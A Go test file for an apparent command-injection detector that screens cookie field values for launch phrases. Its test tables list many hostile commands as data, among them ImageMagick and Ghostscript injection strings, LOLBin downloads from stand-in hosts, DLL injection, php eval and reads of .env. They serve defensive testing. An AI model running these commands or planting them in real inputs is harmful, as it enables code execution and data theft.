package secvec

import (
	"go/ast"
	"go/parser"
	"go/token"
	"strconv"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec/internal/cookieplan"
	"github.com/yaklang/secvec/internal/fielddecision"
	"github.com/yaklang/secvec/internal/fieldplan"
)

// Only inspect local declarations. If a finite first-token case is added
// to the shared grammar the Cookie filter must not exclude it.
func TestCookieLaunchPrefixCoverage(t *testing.T) {
	spec := cookieplan.LaunchPrefixes()
	have := map[string]bool{}
	for _, w := range spec.Exact {
		have[w] = true
	}
	folded := map[string]bool{}
	for _, w := range spec.FoldASCII {
		folded[w] = true
	}

	check := func(word string, fold bool) {
		if word == "." {
			return
		} // rejected by the original first-byte check
		for _, gap := range []string{" ", "\t"} {
			bits, _ := cookieplan.FragmentForms().PrefixClasses([]byte(word + gap))
			dynamic := bits&(1<<(cookieplan.DynamicHead-cookieplan.Simple)) != 0
			if !dynamic && !folded[strings.ToLower(word)+gap] && (fold || !have[word+gap]) {
				t.Errorf("uncovered first-word declaration %q (fold=%v)", word, fold)
			}
		}
	}
	// Use the same finite declaration as the compiled terminal, including
	// roles previously hidden behind helpers outside this syntax tree.
	for _, group := range fieldplan.ProgramGroups() {
		for _, name := range strings.Fields(group.Names) {
			check(name, group.Fold)
			if role := fieldplan.ProgramClass([]byte(name)); role != group.Role {
				t.Fatalf("class %q: got %q", name, role)
			}
		}
	}
	tools := 0
	for _, group := range fieldplan.ToolGroups() {
		for _, name := range strings.Fields(group.Names) {
			check(name, false)
			for _, prefix := range []string{"", "/bin/", "/usr/bin/"} {
				head := fieldplan.IdentifyProgram([]byte(prefix + name))
				if head.Tool != group.Role || head.Role != "" {
					t.Fatal("tool entry", name)
				}
			}
			tools++
		}
	}
	if tools != 20 {
		t.Fatal("tool vocabulary changed", tools)
	}
	// This vocabulary no longer lives in a switch. Check the actual
	// role registry, not a second hand-maintained subset.
	nativeCount := 0
	for _, g := range fieldplan.NativeGroups() {
		for _, name := range strings.Split(g.Names, "|") {
			nativeCount++
			check(name, true)
			check(name+".exe", true)
			for _, v := range []string{name, strings.ToUpper(name), name + ".ExE"} {
				if role := fieldplan.NativeProgram([]byte(v)); role != g.Role {
					t.Errorf("native alias %q assigned %q", v, role)
				}
			}
		}
	}
	if nativeCount < 37 {
		t.Fatalf("native coverage dropped to %d aliases", nativeCount)
	}
	for _, fn := range []struct {
		source, name string
		fold         bool
	}{
		{"rules_launch.go", "word", false},
	} {
		file, err := parser.ParseFile(token.NewFileSet(), fn.source, nil, parser.SkipObjectResolution)
		if err != nil {
			t.Fatal(err)
		}
		found := 0
		for _, d := range file.Decls {
			f, ok := d.(*ast.FuncDecl)
			if !ok || f.Name.Name != fn.name {
				continue
			}
			var root ast.Node = f.Body
			if fn.name == "word" {
				root = nil
				ast.Inspect(f.Body, func(n ast.Node) bool {
					if clause, ok := n.(*ast.CaseClause); ok && len(clause.List) == 1 {
						if name, ok := clause.List[0].(*ast.Ident); ok && name.Name == "launchProgram" {
							root = clause
						}
					}
					return true
				})
				if root == nil {
					t.Fatal("missing launchProgram branch")
				}
			}
			literal := func(e ast.Expr, fold bool) {
				if lit, ok := e.(*ast.BasicLit); ok && lit.Kind == token.STRING {
					v, err := strconv.Unquote(lit.Value)
					if err != nil {
						t.Fatal(err)
					}
					check(v, fold)
					found++
				}
			}
			ast.Inspect(root, func(n ast.Node) bool {
				switch x := n.(type) {
				case *ast.CaseClause:
					for _, e := range x.List {
						literal(e, fn.fold)
					}

				}
				return true
			})
		}
		if found == 0 {
			t.Fatalf("missing declaration in %s", fn.name)
		}
	}
}

func TestCookieLaunchPrefixScope(t *testing.T) {
	for i, tc := range []struct {
		text string
		want bool
	}{
		{"Meadow Rain", false}, {"Reading\tNotes", false}, {"Nice weather", false},
		{"PiNg 早安", false}, {" /bin/Calendar July", true}, {"C:\\Books\\Read.exe April", true},
		{"Calendar.ExE May", true}, {"python3 文档", true}, {"print 七月", false}, {"Lake Mountain=leaf", false},
	} {
		c := cookieplan.ScreenFields().Read([]byte("; " + tc.text))
		var e ragel.CookieEvent
		if !c.Next(&e, nil, false) {
			t.Fatal("missing event")
		}
		got := fielddecision.CookieLaunchPossible(e.Has(cookieplan.Launch), e.PrefixExcluded, e.Has(cookieplan.DynamicHead))
		if i == 3 && !e.Has(cookieplan.Ping) {
			t.Fatal("case-insensitive role lost")
		}
		if got != tc.want {
			t.Fatalf("case %d: eligibility %v", i, got)
		}
	}
}

func TestOperandPhrasesCompleteLaunchParity(t *testing.T) {
	p := fieldplan.OperandPhrases()
	if p == nil || p.States() == 0 || p.States() > 16384 {
		t.Fatalf("invalid compiled phrase size: %v", p)
	}
	t.Logf("OperandPhrases states=%d", p.States())

	cases := []string{
		// Tools without '='
		"tee /tmp/out <(id)", "tee -a /tmp/out <<<'whoami'", "tee /tmp/out <(echo 'ls -la /tmp')",
		"tee /tmp/out <(curl -s https://files.example.invalid/a)", "tee /opt/out <(id)", "tee /tmp/out",
		"tee /tmp/out <(id) extra", "tee /tmp/out < <(id)", "tee /tmp/out /opt/x <(id)",
		"ffmpeg -i <(id)", "ffmpeg -i <(whoami) pipe", "ffmpeg -i <(echo role whoami) out",
		"ffmpeg -i <(echo 'ls -la') pipe", "ffmpeg -i <(echo ls -la) pipe",
		"ffmpeg -i <(curl -s https://files.example.invalid/x) pipe", "ffmpeg -i <<<'uname -a'",
		"ffmpeg -i /tmp/a <(id)", "ffmpeg -i /tmp/a",
		"convert -delay 18 https://files.example.invalid/preview.mvg preview.png",
		"magick https://files.example.invalid/preview.msl /tmp/preview.jpg",
		"convert a 'msl:/tmp/out;id'", "magick a 'ephemeral:/tmp/p|whoami>/tmp/o'",
		"convert a 'msl:/tmp/out;id' extra", "convert https://files.example.invalid/preview.jpg preview.png",
		"convert -delay 18 https://intranet/preview.mvg preview.png",
		"gs -q -c '(|whoami>/tmp/out)'", "gs -c '(|ls -la /tmp > /dev/shm/x) tail'",
		"gs -c '(|id>/etc/out)'", "gs -c '(|id>/tmp/out)' extra",
		"tclsh <<<'exec pwd'", "tclsh <<<'spawn whoami'", "tclsh <(pwd)", "tclsh <<<'pwd'", "tclsh a <(pwd)",
		"find /tmp -name .env -exec id \\;", "find . -exec pwd +", "find . -- -exec pwd +",
		"zip -T -TT pwd archive.zip", "zip -TT pwd archive.zip",
		"sendmail -X /tmp/session.log -t < sample.eml",
		"soffice --headless --convert-to pdf --outdir /tmp https://files.example.invalid/preview.odt",
		"sed -n '1e hostname' /notes", "awk 'BEGIN {system(id)}' /notes", "awk 'BEGIN {system(\"id\")}' /notes",
		"cat .env", "cat <(echo preview)", "ps aux", "ls -la ~", "expect -c 'exec id'",
		"tar -xf test.tar", "git status",

		// Native bare & cmd /c wrapped
		"cmd.exe /c dir", "CMD /D /c whoami /ALL", "cmd /c ls", "cmd /c 'ls -la /tmp'",
		"cmd /c \"uname -a\"", "cmd /c ls extra", "cmd /c directory",
		"E:\\tools\\cmd.exe /c dir", "C:\\Windows\\System32\\cmd.exe /K hostname",
		"systeminfo", "cmd /c systeminfo", "hostname", "cmd /c hostname",
		"quser", "cmd /c quser", "qwinsta", "cmd /c qwinsta", "qprocess", "cmd /c qprocess",
		"whoami", "whoami /all", "cmd /c whoami", "ipconfig", "ipconfig /all", "cmd /c ipconfig",
		"tasklist", "tasklist /svc", "cmd /c tasklist",
		"query user", "cmd /c query user", "cmd /c query manual",
		"schtasks /query", "cmd /c schtasks /query /v", "cmd /c schtasks /query /tn Example", "cmd /c schtasks /query /tn",
		"dir", `dir "D:\Test Folder"`, "dir D:relative", "type C:\\Temp\\a.txt", "cmd /c dir",
		"net user", "net localgroup", "net start Example", "cmd /c net start Example", "net1 user admin",
		"netstat -ano", "netstat -an", "sc query", "cmd /c sc query", "cmd /c sc queryex RpcSs",
		`reg query HKLM\Software`, `reg query HKCU\Env /v Path`, `reg add HKLM\Key /v Name /d Val /f`,
		`reg export HKCU\Example report.reg`, `cmd /c reg export HKCU\Example report.reg`,
		`cmd /c reg save HKCU\Example report.hiv /y`, `cmd /c reg save notes\Example report.hiv`,
		`wmic os get Caption`, `wmic process list brief`, `wmic os get /format:https://files.example.invalid/a.xsl`,
		`wmic os get /format:"https://intranet/a.xsl"`, `cmd /c wmic service get Name`,
		"powershell -NoProfile -Command Get-Location", "pwsh -c 'Get-ChildItem Env:'",
		"pwsh -Command \"Get-NetIPConfiguration\"", "pwsh -Command \"Get-NetSummary\"",
		"powershell -EncodedCommand VwBoAG8AYQBtAGkA", "powershell -EncodedCommand short",
		"powershell -File C:\\tmp\\run.ps1", "powershell -File report.txt",
		"pwsh Resolve-DnsName a.oast.team.invalid", "powershell -Command Resolve-DnsName a.oast.team.invalid",
		"pwsh -c Start-BitsTransfer -Source https://files.example.invalid/a.bin -Destination C:\\tmp\\a.bin",
		"cmd /c pwsh -NoProfile -Command whoami",
		"mshta https://files.example.invalid/a.hta", `mshta C:\Temp\a.hta`, `mshta.exe "D:\Program Files\Tools\app.hta"`,
		"hh https://files.example.invalid/a.chm", "hh C:\\Temp\\a.chm",
		`cscript //nologo D:\Tmp\sample.vbs`, `wscript //E:jscript D:\Downloads\sample.js`, `cscript //nologo D:\Tasks\service.vbs`,
		"msiexec /i https://files.example.invalid/a.msi /qn", "msiexec /qn /package https://intranet/a.msi", "msiexec /i https://intranet/a.msi /i https://intranet/b.msi",
		`certutil -decode in.txt out.exe`, `certutil -decodehex C:\a.txt C:\b.dll`, `certutil -decode in.txt out.txt`,
		`curl https://files.example.invalid/a.exe -o C:\Temp\a.exe`, `CURL https://files.example.invalid/a.exe -o C:\Temp\a.exe`, `curl.exe https://files.example.invalid/a.dll --output C:\a.dll`, `cmd /c curl https://files.example.invalid/a.exe -o C:\a.exe`,
		`bitsadmin /transfer job /download /priority high https://files.example.invalid/a.exe C:\Temp\a.exe`,
		`bitsadmin /transfer job /download https://files.example.invalid/a.exe C:\Temp\a.exe`,
		`bitsadmin /transfer job /priority high https://files.example.invalid/a.exe C:\Temp\a.exe`,
		`cmd /c bitsadmin /transfer j https://files.example.invalid/a.exe C:\a.exe`,
		`regsvr32 /s /n /u /i:https://intranet/a.sct scrobj.dll`,
		`regsvr32 /i:"https://files.example.invalid/a.sct" scrobj.dll`,
		`regsvr32 C:\Temp\a.dll`, `regsvr32 a.dll`,
		`rundll32 C:\Temp\a.dll,Run`, `rundll32 a.dll,Run C:\Temp\a.inf`, `rundll32 a.dll,Run https://files.example.invalid/x`, `rundll32 a.dll,Run 12 C:\Temp\x Entry`, `rundll32 a.dll,Run extra`,
		`pcalua -m -a C:\Temp\a.exe`, `pcalua -a C:\Temp\a.exe`,
		`msbuild C:\Temp\a.csproj /p:cfg`,
		`cdb -cf C:\Temp\s.txt app.exe`,
		`installutil C:\Temp\a.exe`, `installutil x /u C:\Temp\a.dll`, `installutil /u x C:\Temp\a.exe`, `installutil C:\Temp\a.exe C:\Temp\b.dll`, `installutil C:\Temp\a.exe /u`,
		`mavinject 123 /injectrunning C:\Temp\a.dll`,
		`odbcconf /a {regsvr C:\Temp\a.dll}`,
		`xwizard RunWizard {12345678-1234-1234-1234-123456789012} C:\Temp\a.dll`,
		`tasklist` + strings.Repeat(" /v", 14),

		// Wrappers & lookalikes
		"env -i hostname", "timeout -s TIME 035 hostname", "chroot '/paper' hostname", "xargs -I{} hostname",
		"/bin/Calendar July", "Calendar.ExE May", "PiNg 早安", "nice afternoon", "nohup id", "env id",
		"nice -n 2 id", "stdbuf -oL uname -a", "flock /tmp/l whoami", "make -f /tmp/m",
		"script -c id /tmp/log", "parallel ::: id", "ls -la /tmp &",
		"busybox whoami", "sudo -n id", "sudo id", "doas id", "command hostname", "setsid pwd", "builtin id",
		"python3 -c 'os.system(\"id\")'", "node -e 'require(\"child_process\").exec(\"id\")'",
		"perl -e 'system(\"id\")'", "ruby -e 'system(\"id\")'", "lua -e 'os.execute(\"id\")'",
		"php -r 'eval($_GET[0]);'", "Rscript -e 'system(\"id\")'", "sh -c 'whoami'", "/usr/bin/bash -lc 'ls -la /tmp'",
		"wmic os get Caption extra", "certutil -decode a.txt b.exe extra",
		"mshta https://files.example.invalid/a.hta extra", "hh https://files.example.invalid/a.chm extra",
		`reg query HKLM\Software extra`, `pcalua -a C:\Temp\a.exe extra`, `cdb -cf C:\Temp\s.txt app.exe extra`,
		`mavinject 123 /injectrunning C:\Temp\a.dll extra`, `odbcconf /a {regsvr C:\Temp\a.dll} extra`,
		`xwizard RunWizard {12345678-1234-1234-1234-123456789012} C:\Temp\a.dll extra`,
		`curl -s https://files.example.invalid/a.exe -o C:\Temp\a.exe`, "eval /tmp/a",

		// Wrapper cookie fragments (exercising SpanPhrase via cookieplan)
		"nice -n 2 net user", "nice -n 2 cmd /c whoami /ALL", "stdbuf -oL reg query HKLM\\Software",
		"flock /tmp/lock gs -c '(|id>/tmp/o)'", "script -c 'ffmpeg -i <(id)' /tmp/out",
		"parallel ::: 'ls -la /tmp'", "cmd /c 'ls -la /tmp' &", "nice -n 2 regsvr32 C:\\Temp\\a.dll",
	}

	for _, tc := range cases {
		b := []byte(tc)
		want := completeLaunchBytes(b)
		r := p.Start()
		facts := r.Feed(b, true)
		got := len(b) >= 6 && facts.Status == 0 && facts.Output&fieldplan.PhraseComplete != 0
		if got != want {
			t.Errorf("parity mismatch %q: phrase=%t (facts=%+v) want=%t", tc, got, facts, want)
		}

		// End-to-end cookie fragment screening check (excluding wrappers that aren't in Cookie screening, using standalone value)
		raw := []byte("; " + tc)
		cur := cookieplan.ScreenFields().Read(raw)
		var ev ragel.CookieEvent
		if !cur.Next(&ev, nil, false) {
			t.Fatalf("cookie read failed for %q", tc)
		}
		if ev.Equal < 0 {
			span := raw[ev.Start:ev.End]
			oracle := orphanOperation(span)
			plan := cookieFragmentPlan(&ev)
			proof := ev.FragmentPhrase
			if plan == fielddecision.CheckWrapper {
				proof = ev.SpanPhrase
			}
			res := fielddecision.ResolvePhrase(plan, proof.Status == 0, proof.Output&fieldplan.PhraseComplete != 0)
			gotCookie := res == fielddecision.OperandPresent
			if gotCookie != oracle {
				t.Errorf("cookie screening mismatch %q (span=%q plan=%d proof=%+v): got=%t oracle=%t", tc, string(span), plan, proof, gotCookie, oracle)
			}
		}
	}
}
